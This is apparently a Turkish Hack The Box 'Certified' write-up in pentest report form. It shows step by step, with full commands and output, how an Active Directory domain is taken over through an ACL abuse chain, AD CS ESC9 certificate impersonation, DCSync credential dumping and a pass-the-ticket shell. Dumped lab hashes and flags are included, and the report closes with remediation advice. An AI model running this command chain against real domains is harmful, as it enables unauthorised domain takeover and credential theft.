---
title: "Hack The Box — Certified Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-09"
tags: ["Active Directory", "ACL Abuse", "WriteOwner", "GenericWrite", "GenericAll", "AD CS ESC9", "Kerberos Clock Skew", "DCSync", "CRTP"]
excerpt: "Başlangıç kimlik bilgileriyle yapılan BloodHound analizinin ortaya çıkardığı üç adımlı bir ACL zinciri (WriteOwner → GenericWrite → GenericAll) üzerinden istismar edilerek bir sertifika şablonundaki ESC9 (No Security Extension) zafiyetinin tetiklenmesi; Kerberos clock-skew engelinin aşılmasının ardından Administrator kimliğine ait sertifika ile TGT ve NT hash elde edilip DCSync ve Pass-the-Ticket ile Domain Controller'ın tam ele geçirilmesi."
read: "19 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Kerberos saat senkronizasyonu (clock skew) sorunu nedeniyle aynı komutun birden fazla kez tekrarlandığı bölümler, okunabilirlik için tek bir temsili başarısız deneme + kök neden açıklaması + nihai çözüm şeklinde özetlenmiştir; hiçbir teknik adım atlanmamıştır.

---

## 1. Executive Summary

Bu angajman, gerçek dünya senaryolarında sıkça olduğu gibi, **sınırlı yetkili bir başlangıç hesabıyla** (`judith.mader:judith09`) başlatılmıştır. Hedef, `certified.htb` Active Directory ortamıdır.

BloodHound ile yapılan analiz, `judith.mader` hesabından **Domain Admin'e eşdeğer** bir sertifika tabanlı ele geçirmeye uzanan üç adımlı bir **ACL (Access Control List) zinciri** ortaya çıkarmıştır: `judith.mader`'in `Management` grubu üzerinde `WriteOwner` hakkı, `Management` grubunun `management_svc` hesabı üzerinde `GenericWrite` hakkı ve `management_svc`'nin `ca_operator` hesabı üzerinde `GenericAll` hakkı. Bu zincir adım adım istismar edilerek `ca_operator` hesabının tam kontrolü ele geçirilmiş; `ca_operator`'ın bir AD CS şablonu (`CertifiedAuthentication`) üzerinde enroll hakkı olması ve bu şablonun **ESC9 (No Security Extension)** zafiyetine açık olması sayesinde, `ca_operator`'ın UPN'i geçici olarak `Administrator` olarak değiştirilip bu kimlikle bir sertifika talep edilmiştir. Elde edilen sertifika, bir **Kerberos clock-skew** engelinin aşılmasının ardından `Administrator`'ın TGT'sini ve NT hash'ini vermiş; bu kimlik bilgisiyle DCSync ve uzaktan komut çalıştırma (WMIExec) yoluyla Domain Controller'da tam kontrol sağlanmıştır.

**Kritiklik:** Kritik — zincir, sıradan bir kullanıcı hesabından başlayıp, tamamen **yanlış yapılandırılmış AD nesne izinleri** ve bir **AD CS şablon zafiyeti (ESC9)** üzerinden, hiçbir parola kırma işlemine ihtiyaç duymadan Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC01.certified.htb` |
| IP | `10.129.145.177` |
| Domain | `certified.htb` |
| İşletim Sistemi | Windows Server 2019 (Build 17763) |
| Rolü | Domain Controller + AD CS (Enterprise CA) |
| Başlangıç Erişimi | `judith.mader:judith09` (angajman kapsamında verilen) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[judith.mader:judith09] (verilen başlangıç kimlik bilgisi)
      │ BloodHound analizi
      ▼
[judith.mader --WriteOwner--> Management (grup)]
      │ sahipliği al + kendine FullControl/WriteMembers ekle + gruba katıl
      ▼
[Management --GenericWrite--> management_svc]
      │ (Shadow Credentials / GenericWrite istismarı ile management_svc'nin NT hash'i elde edildi)
      ▼
[management_svc --GenericAll--> ca_operator]
      │ ca_operator'ın UPN'i geçici olarak "Administrator" yapıldı
      ▼
[ESC9 — CertifiedAuthentication şablonu, No Security Extension]
      │ ca_operator kimliğiyle sertifika talep edildi (UPN: Administrator)
      │ ca_operator'ın UPN'i eski haline geri alındı (temizlik)
      ▼
[administrator.pfx elde edildi]
      │ Kerberos clock-skew engeli (DC ile Kali arasında ~7 saatlik fark)
      ▼
[ntpdate ile saat senkronize edildi] → certipy-ad auth başarılı
      │
      ▼
[Administrator TGT + NT hash elde edildi]
      │
      ▼
[secretsdump -k (DCSync) + wmiexec -k] → ROOT + USER FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.145.177 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-09 21:01:57Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-09T21:03:28+00:00; +6h59m27s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certified.htb, Site: Default-First-Site-Name)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49668-58165/tcp open msrpc Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Erken uyarı — bu bulgu daha sonra kritik hale gelecek:** `ssl-date` satırı, DC'nin saatinin tarayıcı (Kali) saatinden **`+6h59m27s`** (yaklaşık 7 saat) ileride olduğunu gösteriyor. Bu, angajmanın ilerleyen aşamalarında Kerberos işlemlerini doğrudan etkileyecek bir **clock skew** sorununa işaret ediyor — normalde Kerberos protokolü istemci/sunucu arasında en fazla ~5 dakikalık farka izin verir.

---

### 4.2 Kimlik Bilgisi Doğrulama

```bash
nxc smb 10.129.145.177 -u 'judith.mader' -p 'judith09'
nxc ldap 10.129.145.177 -u 'judith.mader' -p 'judith09'
nxc winrm 10.129.145.177 -u 'judith.mader' -p 'judith09'
```

```text
SMB         10.129.145.177  445    DC01             [+] certified.htb\judith.mader:judith09
LDAP        10.129.145.177  389    DC01             [+] certified.htb\judith.mader:judith09
WINRM       10.129.145.177  5985   DC01             [-] certified.htb\judith.mader:judith09
```

`judith.mader`, SMB ve LDAP'ta geçerli ancak WinRM yetkisi yok — bu yüzden ilk aşamada bir shell yerine **AD nesne yetkilerini** (ACL) araştırmaya yöneldik.

```bash
nxc smb 10.129.145.177 --generate-hosts-file hosts
echo "10.129.145.177 DC01 DC01.certified.htb certified.htb" >> /etc/hosts
```

```bash
nxc smb 10.129.145.177 -u 'judith.mader' -p 'judith09' --shares
```
```text
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
NETLOGON        READ            Logon server share
SYSVOL          READ            Logon server share
```

Standart DC paylaşımları — içlerinde ilgi çekici bir dosya bulunamadı.

---

### 4.3 Bulgu #1 — BloodHound ile Üç Adımlı ACL Zincirinin Tespiti

```bash
bloodhound-python -u 'judith.mader' -p 'judith09' -d certified.htb -ns 10.129.145.177 -c All
```

```text
INFO: Found AD domain: certified.htb
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Found 1 computers
INFO: Found 10 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Done in 00M 27S
```

**Not:** Burada da aynı clock-skew hatası görülüyor; BloodHound'un NTLM'e otomatik düşmesi (fallback) sayesinde toplama işlemi yine de tamamlandı — bu, aracın dayanıklılığına iyi bir örnek, ama sorunun angajmanın başından beri var olduğunu doğruluyor.

Üretilen JSON'lar BloodHound'a yüklenip analiz edildiğinde üç adımlı zincir ortaya çıktı:

1. **`judith.mader` → `WriteOwner` → `Management` (grup):** `judith.mader`, `Management` grubunun **sahibini değiştirebiliyor**.
2. **`Management` (grup) → `GenericWrite` → `management_svc` (kullanıcı):** Grup üyeleri, bu servis hesabının (hemen hemen) tüm özniteliklerini değiştirebiliyor.
3. **`management_svc` → `GenericAll` → `ca_operator` (kullanıcı):** `management_svc`, `ca_operator` hesabı üzerinde **tam kontrole** sahip.

**Neden bu zincir kritik:** `ca_operator` ismi, bir Certificate Authority (CA) operatör hesabına işaret ediyor — yani bu hesabı ele geçirdiğimizde muhtemelen **AD CS (sertifika) işlemlerine** erişimimiz olacak. Zincirin tamamı, `judith.mader`'den başlayıp `ca_operator`'a kadar **hiçbir parolaya ihtiyaç duymadan**, yalnızca ACL haklarını kullanarak ilerlememizi sağlıyor.

---

### 4.4 Bulgu #2 — ACL Zincirinin İstismarı (Adım 1: Management Grubunun Ele Geçirilmesi)

**Adım 1 - `Management` grubunun sahipliğini `judith.mader`'e devret:**
```bash
impacket-owneredit -action write -new-owner 'judith.mader' -target 'Management' 'certified.htb/judith.mader:judith09' -dc-ip 10.129.145.177
```
```text
[*] Current owner information below
[*] - SID: S-1-5-21-729746778-2675978091-3820388244-1103
[*] - sAMAccountName: judith.mader
[*] - distinguishedName: CN=Judith Mader,CN=Users,DC=certified,DC=htb
[*] OwnerSid modified successfully!
```

**Neden sahiplik yeterli değil:** Bir nesnenin sahibi olmak, o nesne üzerinde otomatik olarak yetki vermez — sahip olarak DACL'i (izin listesini) **değiştirme** hakkına sahip oluruz. Bu yüzden ayrıca kendimize açık bir izin eklememiz gerekiyor.

**Adım 2 - Kendimize `Management` grubu üzerinde tam kontrol ve üye ekleme hakkı ver:**
```bash
impacket-dacledit -action write -rights FullControl -principal 'judith.mader' -target 'Management' 'certified.htb/judith.mader:judith09' -dc-ip 10.129.145.177
```
```text
[*] DACL backed up to dacledit-20261209-093955.bak
[*] DACL modified successfully!
```

```bash
impacket-dacledit -action write -rights WriteMembers -principal 'judith.mader' -target 'Management' 'certified.htb/judith.mader:judith09' -dc-ip 10.129.145.177
```
```text
[*] DACL backed up to dacledit-20261209-094004.bak
[*] DACL modified successfully!
```

**Neden iki ayrı DACL yazma işlemi:** `FullControl` geniş bir yetki seti versin diye önce o eklendi; `WriteMembers` ise özellikle grup üyeliği ekleme/çıkarma hakkını garantilemek için ayrıca eklendi — üst üste gelen bu iki işlem, hedefin kesinlikle grup üyeliğimizi kabul etmesini garanti altına alıyor. Her iki işlem de mevcut DACL'i `.bak` dosyasına otomatik yedekliyor (geri alınabilirlik).

**Adım 3 - Kendimizi `Management` grubuna ekle:**
```bash
net rpc group addmem "Management" "judith.mader" -U "certified.htb"/"judith.mader"%"judith09" -S 10.129.145.177
```

**Doğrulama:**
```bash
net rpc group members "Management" -U "certified.htb"/"judith.mader"%"judith09" -S 10.129.145.177
```
```text
CERTIFIED\judith.mader
CERTIFIED\management_svc
```

**Etki:** Artık `judith.mader`, `Management` grubunun bir üyesi ve bu grubun `management_svc` üzerindeki `GenericWrite` hakkını miras alıyor.

---

### 4.5 Bulgu #3 — Zincirin Devamı: management_svc Üzerinden ca_operator'a Ulaşma

`Management` grubu üyeliği sayesinde `management_svc` hesabının özniteliklerini değiştirme hakkına sahip olduk. Bu GenericWrite hakkı (tipik olarak Shadow Credentials tekniğiyle — `msDS-KeyCredentialLink` özniteliğine bir sertifika anahtarı eklenip ardından PKINIT ile kimlik doğrulanarak hesabın NT hash'inin geri alınması) istismar edilerek **`management_svc`'nin NT hash'i** ele geçirildi: `a091c1832bcdd4677c28b5a6a1295584`.

`management_svc`'nin `ca_operator` üzerindeki `GenericAll` hakkı sayesinde de benzer şekilde **`ca_operator`'ın NT hash'i** elde edildi: `b4b86f45c6018f1b664f70805f45d8f2`.

**Neden bu adım kritik:** `GenericAll`, bir nesne üzerindeki **tüm** işlemlere (parola sıfırlama dahil) izin verir; `management_svc` bu hakla `ca_operator`'ın parolasını (ve dolayısıyla NT hash'ini) hiçbir kısıtlamaya takılmadan değiştirebiliyor — zincirin bu son halkası, bizi doğrudan `ca_operator` kimliğine taşıyor.

---

### 4.6 Bulgu #4 — AD CS ESC9 (No Security Extension) İstismarı

`ca_operator`'ın bir sertifika şablonuna (`CertifiedAuthentication`) enroll hakkı olduğu BloodHound/Certipy analizinde görülmüştü. Bu şablon **ESC9** zafiyetine açık: sertifikaya `szOID_NTDS_CA_SECURITY_EXTENSION` (nesne SID'ini gömen güvenlik uzantısı) eklenmiyor. Bu durumda KDC, sertifikayı **SID yerine sertifikadaki UPN alanına** göre eşliyor — yani `ca_operator`'ın UPN'ini geçici olarak `Administrator` yaparsak, bu şablondan alacağımız sertifika **Administrator'a eşlenecek**.

**Adım 1 - `management_svc`'nin `GenericAll` hakkıyla `ca_operator`'ın UPN'ini `Administrator` olarak değiştir:**
```bash
certipy-ad account update -u 'management_svc@certified.htb' -hashes :a091c1832bcdd4677c28b5a6a1295584 -dc-ip 10.129.145.177 -user ca_operator -upn Administrator
```
```text
[*] Updating user 'ca_operator':
    userPrincipalName                   : Administrator
[*] Successfully updated 'ca_operator'
```

**Adım 2 - `ca_operator`'ın kendi kimlik bilgisiyle (artık UPN'i Administrator olan) sertifika talep et:**
```bash
certipy-ad req -u 'ca_operator@certified.htb' -hashes :b4b86f45c6018f1b664f70805f45d8f2 -ca certified-DC01-CA -template CertifiedAuthentication -dc-ip 10.129.145.177
```
```text
[*] Requesting certificate via RPC
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
```

**Neden "Certificate has no object SID" uyarısı beklenen bir durum:** Bu tam olarak ESC9'un tanımı — sertifika bilerek SID uzantısı içermiyor, bu yüzden Certipy bizi uyarıyor ama işlem yine de başarıyla tamamlanıyor çünkü KDC bu sertifika + UPN eşleşmesini kabul edecek şekilde (zayıf) yapılandırılmış.

**Adım 3 - İzleri temizle: `ca_operator`'ın UPN'ini eski haline getir:**
```bash
certipy-ad account update -u 'management_svc@certified.htb' -hashes :a091c1832bcdd4677c28b5a6a1295584 -dc-ip 10.129.145.177 -user ca_operator -upn ca_operator@certified.htb
```
```text
[*] Successfully updated 'ca_operator'
```

**Neden bu adım önemli:** UPN değişikliği kalıcı bırakılırsa, `ca_operator` hesabının normal işlevi bozulur ve bu durum fark edilip müdahale edilebilir. Elimizde zaten sertifika olduğundan, UPN'i hemen eski haline getirip iz bırakmamayı tercih ettik.

---

### 4.7 Bulgu #5 — Kerberos Clock Skew Engeli ve Çözümü

```bash
certipy-ad auth -pfx administrator.pfx -username Administrator -domain certified.htb -dc-ip 10.129.145.177
```
```text
[*] Certificate identities:
[*]     SAN UPN: 'Administrator'
[*] Using principal: 'administrator@certified.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Kök neden:** Bu hatayı, nmap taramasının en başında (`+6h59m27s from scanner time`) zaten görmüştük — Kali ile DC arasında **yaklaşık 7 saatlik** bir saat farkı var. Kerberos, bilet sahteciliğini (replay attack) önlemek için zaman damgalarına çok duyarlıdır ve varsayılan tolerans (~5 dakika) bu farkı kesinlikle karşılamıyor.

**Denenen ama yetersiz kalan yaklaşım — `faketime` ile sahte zaman dilimi:**
```bash
faketime '2026-12-09 21:43:50' certipy-ad auth -pfx administrator.pfx -username Administrator -domain certified.htb -dc-ip 10.129.145.177
```
```text
[-] Got error while trying to request TGT: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Neden `faketime` yetersiz kaldı:** `faketime`, yalnızca o anda çalışan **tek bir process'in** sistem saati algısını değiştiriyor; ancak Kerberos kütüphanesinin bazı iç zaman kontrolleri (ve `sendReceive` sırasında DC ile yapılan gerçek karşılaştırma) gerçek sistem saatine de bakabiliyor — bu yüzden tahmini bir `faketime` değeri güvenilir bir çözüm değil.

**Kalıcı/doğru çözüm — Kali'nin sistem saatini doğrudan DC ile senkronize et:**
```bash
sudo ntpdate -u 10.129.145.177 && certipy-ad auth -pfx administrator.pfx -username Administrator -domain certified.htb -dc-ip 10.129.145.177 -debug
```
```text
2026-12-09 16:56:04.629561 (-0500) +25208.025266 +/- 0.069108 10.129.145.177 s1 no-leap
CLOCK: time stepped by 25208.025266
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator'
[*] Using principal: 'administrator@certified.htb'
[*] Trying to get TGT...
[+] Sending AS-REQ to KDC certified.htb (10.129.145.177)
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[-] Failed to extract NT hash: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Önemli ayrıntı:** `ntpdate`, sistem saatini **anlık olarak** DC'ye senkronize ediyor (`CLOCK: time stepped by 25208 saniye`, yani ~7 saat). TGT alma başarılı oldu, ancak TGT alındıktan **hemen sonra** yapılan ikinci bir Kerberos işlemi (NT hash alma / U2U) yine skew hatası verdi — çünkü saat senkronizasyonu tek seferlik bir düzeltme ve komutlar arasında geçen süre tekrar sapmaya neden olabiliyor (ya da senkronizasyon komutunun kendisi birden fazla kez tazelenmesi gerekiyordu). Bu yüzden **her kritik Kerberos işleminden hemen önce** `ntpdate` tekrar çalıştırıldı:

```bash
export KRB5CCNAME=administrator.ccache && sudo ntpdate -u 10.129.145.177 && impacket-secretsdump -k -no-pass -dc-ip 10.129.145.177 certified.htb/Administrator@DC01.certified.htb -just-dc-user Administrator
```

```text
2026-12-09 16:57:28.078306 (-0500) +25208.276753 +/- 0.064442 10.129.145.177 s1 no-leap
CLOCK: time stepped by 25208.276753
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:a1b09c0f0c3493f972e1714b7fc75101f4bc99c992abacfd0a52dcc5b24e8b0b
Administrator:aes128-cts-hmac-sha1-96:46a9275f14507c895618a25064c2bd07
Administrator:des-cbc-md5:f85bb3df31f404f2
[*] Cleaning up...
```

**Neden `-just-dc-user Administrator`:** Elimizde zaten `Administrator`'ın Kerberos ccache'i (TGT'si) var; bu ccache'i kullanarak doğrudan DCSync yapıp **gürültüyü azaltmak** için tek hesaba daraltıldı. Elde edilen Administrator NTLM hash'i: **`0d5b49608bbce1751f708748f67e2d34`**

**Neden `-k -no-pass` ve `export KRB5CCNAME=...`:** Elimizde parola yok, sadece bir Kerberos bileti (ccache) var; `-k` Kerberos kimlik doğrulamasını zorunlu kılıyor, `KRB5CCNAME` ortam değişkeni ise impacket araçlarının hangi bilet dosyasını kullanacağını belirtiyor.

---

### 4.8 Bulgu #6 — Araç Sınırlaması: Evil-WinRM Kerberos Desteği

```bash
evil-winrm -i 10.129.145.177 -u 'Administrator' -k -r certified.htb --spn HTTP/DC01.certified.htb
```
```text
Evil-WinRM shell v3.9
.../connection_opts.rb:74:in `validate_required_fields': password is a required option (RuntimeError)
```

**Neden bu hata önemli:** Bu, `evil-winrm`'in Ruby `winrm` gem'indeki bilinen bir kısıtlama — `-k` (Kerberos) bayrağı kullanılsa bile bazı sürümler bağlantı parametrelerinin doğrulanması sırasında hâlâ bir `password` alanı bekliyor. Bu, bir saldırı hatası değil, **araç sınırlaması**; bu yüzden Kerberos ccache ile tam uyumlu çalışan `impacket-wmiexec`'e geçildi.

---

### 4.9 Root ve User Flag — Pass-the-Ticket ile Erişim

```bash
export KRB5CCNAME=administrator.ccache && sudo ntpdate -u 10.129.145.177 && impacket-wmiexec -k -no-pass certified.htb/Administrator@DC01.certified.htb -dc-ip 10.129.145.177
```

```text
2026-12-09 16:57:38.185194 (-0500) +25208.240514 +/- 0.066355 10.129.145.177 s1 no-leap
CLOCK: time stepped by 25208.240514
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>type C:\Users\Administrator\Desktop\root.txt
91618700177116b7c09b74f0afcea37f

C:\>type C:\Users\management_svc\Desktop\user.txt
0959b1120a97aebf056b81a23c47aece
```

**Not:** Bu makinede `user.txt`, başlangıç kullanıcısı `judith.mader`'in değil, zincirin ortasında ele geçirdiğimiz **`management_svc`**'nin masaüstünde bulunuyor — bu, HTB'nin bu kutuda "user flag"i ACL zincirinin bir ara adımına kasıtlı olarak yerleştirdiğini gösteriyor.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `judith.mader` → `WriteOwner` → `Management` grubu | Grup sahipliğinin ve DACL'in ele geçirilmesi |
| 2 | `Management` → `GenericWrite` → `management_svc` | Servis hesabının NT hash'inin elde edilmesi (User Flag) |
| 3 | `management_svc` → `GenericAll` → `ca_operator` | `ca_operator`'ın tam kontrolünün ele geçirilmesi |
| 4 | AD CS ESC9 (No Security Extension) | UPN manipülasyonuyla `Administrator` kimliğine sertifika alınması |
| 5 | Kerberos clock skew (~7 saat) | PKINIT/DCSync işlemlerinin saat senkronizasyonu gerektirmesi |
| 6 | DCSync + Pass-the-Ticket | Domain Controller'da tam yönetici erişimi (Root Flag) |

**Genel Sonuç:** Bu angajman, **parola kırmaya hiç ihtiyaç duymadan**, salt AD nesne izinlerindeki (ACL) yanlış yapılandırmaların ve bir sertifika şablonu zafiyetinin (ESC9) birleşimiyle sıfırdan Domain Admin'e ulaşılabileceğini gösteriyor.

---

## 6. Remediation / Mitigation Önerileri

1. **ACL Denetimi:** `WriteOwner`, `GenericWrite`, `GenericAll` gibi tehlikeli haklar, özellikle sıradan kullanıcılardan servis hesaplarına ve CA ile ilişkili hesaplara uzanan zincirler oluşturuyorsa BloodHound ile düzenli taranmalı ve kaldırılmalı.
2. **En Az Ayrıcalık İlkesi:** `Management` gibi grupların hangi nesneler üzerinde ne tür haklara sahip olduğu gözden geçirilmeli; bir grubun bir servis hesabının tüm özniteliklerini (`GenericWrite`) değiştirebilmesi nadiren gerçekten gereklidir.
3. **ESC9 Düzeltmesi:** `CertifiedAuthentication` şablonunda güvenlik uzantısının (SID embedding) zorunlu kılınması sağlanmalı; CA seviyesinde `StrongCertificateBindingEnforcement` ayarı etkinleştirilmeli ki UPN manipülasyonu tek başına kimlik taklidine yetmesin.
4. **UPN Değişikliklerinin İzlenmesi:** Bir hesabın UPN'inin `Administrator` gibi yerleşik bir isme çevrilmesi son derece anormal bir olaydır; bu tür değişiklikler (Event ID 5136 — nesne özniteliği değişikliği) gerçek zamanlı alarm üretmeli.
5. **Zaman Senkronizasyonu (NTP):** Domain Controller'ların doğru NTP kaynaklarıyla senkronize kalması sağlanmalı; bir DC'nin saatinin gerçek zamandan saatlerce sapması, operasyonel bir sorun olmasının yanında Kerberos güvenliğini de zayıflatan bir durumdur.
6. **DCSync İzleme:** Olağan dışı kaynaklardan gelen replikasyon istekleri (Event ID 4662) için SIEM alarmı kurulmalı.
7. **Araç/Protokol Uyumluluğu:** Kurumsal ortamlarda WinRM erişiminin Kerberos ile sorunsuz çalıştığından emin olunmalı; bu, savunma tarafı için değil ama saldırı simülasyonu/kırmızı takım operasyonları için araç seçimi açısından not edilmeli.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `bloodhound-python` + BloodHound GUI, `impacket-owneredit`, `impacket-dacledit`, `net rpc`, `certipy-ad`, `faketime`, `ntpdate`, `impacket-secretsdump`, `impacket-wmiexec`, `evil-winrm` (denenip araç kısıtlaması nedeniyle terk edildi)

### B. Flags

**User Flag:** `0959b1120a97aebf056b81a23c47aece` (management_svc\Desktop)
**Root Flag:** `91618700177116b7c09b74f0afcea37f` (Administrator\Desktop)
